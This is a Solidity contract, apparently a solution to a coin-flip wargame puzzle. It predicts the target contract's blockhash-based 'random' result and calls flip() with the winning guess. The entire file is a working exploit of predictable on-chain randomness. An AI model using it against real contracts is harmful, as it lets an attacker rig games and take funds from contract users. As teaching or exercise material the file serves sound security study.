// SPDX-License-Identifier: MIT
pragma solidity ^0.9.0;

interface ITarget {
    function flip(bool _guess) external returns (bool);
}

contract AttackCoinFlip {
    ITarget target;
    uint256 FACTOR =
        57896044618658097711785492504343953926634992332820282019728792003956564819968;

    constructor(address targetAddress) {
        target = ITarget(targetAddress);
    }

    function callFlip() external {
        uint256 blockValue = uint256(blockhash(block.number - 1));
        uint256 coinFlip = blockValue / FACTOR;
        bool side = coinFlip == 1 ? true : false;

        target.flip(side);
    }
}
